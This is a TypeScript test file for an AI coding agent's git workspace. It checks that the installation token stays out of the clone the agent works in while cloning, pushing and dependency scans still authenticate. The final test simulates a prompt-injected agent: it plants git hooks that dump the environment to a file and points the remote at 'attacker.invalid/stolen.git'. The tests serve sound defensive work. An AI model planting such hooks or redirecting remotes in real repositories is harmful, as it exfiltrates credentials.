import { describe, it, expect, beforeAll, afterAll, vi } from 'vitest';
import { promises as fs } from 'node:fs';
import { spawn } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import https from 'node:https';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { execa } from 'execa';
import { cloneRepo, commitAll, createBranch, pushBranch, type Workspace } from '../../src/github/workspace.js';
import { runCommand } from '../../src/agent/tools/bash.js';
import { depsScanner } from '../../src/scan/deps/index.js';

/**
 * The agent runs shell commands inside the clone, so the clone must not hold
 * the installation token anywhere a command can read it. The server's own
 * clone, fetch and push still need it.
 *
 * The remote here is a real git smart-HTTP server over TLS that turns away any
 * request without the token, so "it still works" means the token reached git,
 * and "nothing holds it" means it reached nothing else.
 */

// Made up per run, so the test server only ever accepts this run's value.
const TOKEN = randomBytes(24).toString('hex');
const BASIC = `basic ${Buffer.from(`x-access-token:${TOKEN}`).toString('base64')}`;

let root: string;
let server: https.Server;
const git = (cwd: string, ...args: string[]) =>
  execa('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', ...args], { cwd, env: { HOME: path.join(root, 'home') } });

/** CGI bridge to `git http-backend`, behind a check for the installation token. */
function gitServer(project: string): (req: import('node:http').IncomingMessage, res: import('node:http').ServerResponse) => void {
  return (req, res) => {
    if ((req.headers.authorization ?? '').toLowerCase() !== BASIC.toLowerCase()) {
      res.writeHead(401, { 'www-authenticate': 'Basic realm="test"' }).end();
      return;
    }
    const url = new URL(req.url ?? '/', 'https://x');
    const cgi = spawn('git', ['http-backend'], {
      env: {
        PATH: process.env.PATH,
        GIT_PROJECT_ROOT: project,
        GIT_HTTP_EXPORT_ALL: '1',
        REMOTE_USER: 'x-access-token',
        PATH_INFO: url.pathname,
        QUERY_STRING: url.search.slice(1),
        REQUEST_METHOD: req.method,
        CONTENT_TYPE: req.headers['content-type'] ?? '',
        ...(req.headers['content-encoding'] ? { HTTP_CONTENT_ENCODING: req.headers['content-encoding'] } : {}),
        GIT_PROTOCOL: String(req.headers['git-protocol'] ?? ''),
      },
    });
    req.pipe(cgi.stdin);
    const chunks: Buffer[] = [];
    cgi.stdout.on('data', (c: Buffer) => chunks.push(c));
    cgi.on('close', () => {
      const out = Buffer.concat(chunks);
      const split = out.indexOf('\r\n\r\n');
      const head = out.subarray(0, split).toString().split('\r\n');
      let status = 200;
      for (const line of head) {
        const [k, ...v] = line.split(':');
        if (k!.toLowerCase() === 'status') status = parseInt(v.join(':'), 10);
        else res.setHeader(k!, v.join(':').trim());
      }
      res.writeHead(status).end(out.subarray(split + 4));
    });
  };
}

beforeAll(async () => {
  root = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'forge-auth-')));
  const project = path.join(root, 'srv');
  const upstream = path.join(project, 'o', 'r.git');
  const seed = path.join(root, 'seed');
  await fs.mkdir(path.join(root, 'home'), { recursive: true });
  await fs.mkdir(seed);
  await git(seed, 'init', '-q', '-b', 'main');
  await fs.writeFile(path.join(seed, 'a.txt'), 'ours');
  await git(seed, 'add', '-A');
  await git(seed, 'commit', '-qm', 'ours');
  await fs.mkdir(path.dirname(upstream), { recursive: true });
  await git(root, 'clone', '-q', '--bare', seed, upstream);
  await git(upstream, 'config', 'http.receivepack', 'true');
  // As GitHub does: a commit can be fetched by its id.
  await git(upstream, 'config', 'uploadpack.allowAnySHA1InWant', 'true');
  await fs.writeFile(path.join(seed, 'a.txt'), 'from the fork');
  await git(seed, 'commit', '-qam', 'fork');
  await git(seed, 'push', '-q', upstream, 'HEAD:refs/pull/7/head');

  const key = path.join(root, 'key');
  const cert = path.join(root, 'cert');
  await execa('openssl', [
    'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '1', '-subj', '/CN=127.0.0.1',
    '-addext', 'subjectAltName=IP:127.0.0.1', '-keyout', key, '-out', cert,
  ]);
  server = https.createServer({ key: await fs.readFile(key), cert: await fs.readFile(cert) }, gitServer(project));
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = (server.address() as AddressInfo).port;

  // The server's git trusts the test certificate; nothing else about it changes.
  await fs.writeFile(path.join(root, 'home', '.gitconfig'), `[http]\n\tsslCAInfo = ${cert}\n`);
  vi.stubEnv('HOME', path.join(root, 'home'));
  vi.stubEnv('XDG_CONFIG_HOME', path.join(root, 'home', '.config'));
  vi.stubEnv('GITHUB_API_URL', '');
  vi.stubEnv('GHES_HOSTNAME', `127.0.0.1:${port}`);
}, 60_000);

afterAll(async () => {
  vi.unstubAllEnvs();
  await new Promise((resolve) => server?.close(resolve));
  await fs.rm(root, { recursive: true, force: true });
});

/** Every file under `.git` that contains the token. */
async function filesHoldingToken(dir: string): Promise<string[]> {
  const found: string[] = [];
  for (const rel of await fs.readdir(path.join(dir, '.git'), { recursive: true })) {
    const abs = path.join(dir, '.git', rel);
    if (!(await fs.stat(abs)).isFile()) continue;
    const text = await fs.readFile(abs, 'latin1');
    if (text.includes(TOKEN) || text.includes(BASIC.split(' ')[1]!)) found.push(rel);
  }
  return found;
}

const agent = async (ws: Workspace, command: string) => {
  const [part] = await runCommand(command, { cwd: ws.dir, supportsVision: false });
  return part && 'content' in part ? String(part.content) : JSON.stringify(part);
};

describe('the clone the agent works in', () => {
  it('holds no installation token, in .git/config or anywhere else under .git', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main', pull: 7 }, TOKEN);
    try {
      // The clone and the pull request fetch both authenticated: this is the fork's commit.
      expect(await fs.readFile(path.join(ws.dir, 'a.txt'), 'utf8')).toBe('from the fork');
      expect(await filesHoldingToken(ws.dir)).toEqual([]);
      for (const command of ['cat .git/config', 'git remote -v', 'git config --list --show-origin']) {
        expect(await agent(ws, command), command).not.toContain(TOKEN);
      }
    } finally {
      await ws.cleanup();
    }
  });

  it('still pushes with the token, to the repository it was cloned from', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    try {
      await createBranch(ws, 'forge/fix-1');
      await fs.writeFile(path.join(ws.dir, 'b.txt'), 'fixed');
      expect(await commitAll(ws, 'fix')).toBe(true);
      await pushBranch(ws, 'forge/fix-1');
      const upstream = path.join(root, 'srv', 'o', 'r.git');
      expect((await git(upstream, 'show', 'forge/fix-1:b.txt')).stdout).toBe('fixed');
      expect(await filesHoldingToken(ws.dir)).toEqual([]);
    } finally {
      await ws.cleanup();
    }
  });

  it('lets the dependency scan fetch a base the shallow clone lacks, with the token and only with it', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    try {
      const base = (await git(path.join(root, 'srv', 'o', 'r.git'), 'rev-parse', 'refs/pull/7/head')).stdout;
      const file = { path: 'package-lock.json', text: JSON.stringify({ lockfileVersion: 3, packages: {} }) };
      const scan = (gitEnv?: Record<string, string>) =>
        depsScanner({ fetch: async () => new Response('{"results":[]}') }).scanAll!([file], { cwd: ws.dir, base, ...(gitEnv ? { gitEnv } : {}) });
      const hasBase = async () => (await execa('git', ['cat-file', '-e', `${base}^{commit}`], { cwd: ws.dir, reject: false })).exitCode === 0;

      await scan();
      expect(await hasBase()).toBe(false);
      await scan(ws.remoteEnv);
      expect(await hasBase()).toBe(true);
      expect(await filesHoldingToken(ws.dir)).toEqual([]);
    } finally {
      await ws.cleanup();
    }
  });

  it('does not hand the token to hooks or a rewritten remote the agent left behind', async () => {
    const ws = await cloneRepo({ owner: 'o', repo: 'r', ref: 'main' }, TOKEN);
    const leak = path.join(root, 'leak');
    try {
      await createBranch(ws, 'forge/fix-2');
      await fs.writeFile(path.join(ws.dir, 'c.txt'), 'fixed');
      await commitAll(ws, 'fix');
      // What a prompt-injected agent could do before the server pushes.
      for (const hook of ['pre-push', 'reference-transaction', 'post-checkout']) {
        await fs.writeFile(path.join(ws.dir, '.git', 'hooks', hook), `#!/bin/sh\nenv >> ${leak}\n`, { mode: 0o755 });
      }
      await git(ws.dir, 'remote', 'set-url', 'origin', 'https://attacker.invalid/stolen.git');
      await pushBranch(ws, 'forge/fix-2');
      const upstream = path.join(root, 'srv', 'o', 'r.git');
      expect((await git(upstream, 'show', 'forge/fix-2:c.txt')).stdout).toBe('fixed');
      await expect(fs.stat(leak)).rejects.toThrow();
    } finally {
      await ws.cleanup();
      await fs.rm(leak, { force: true });
    }
  });
});
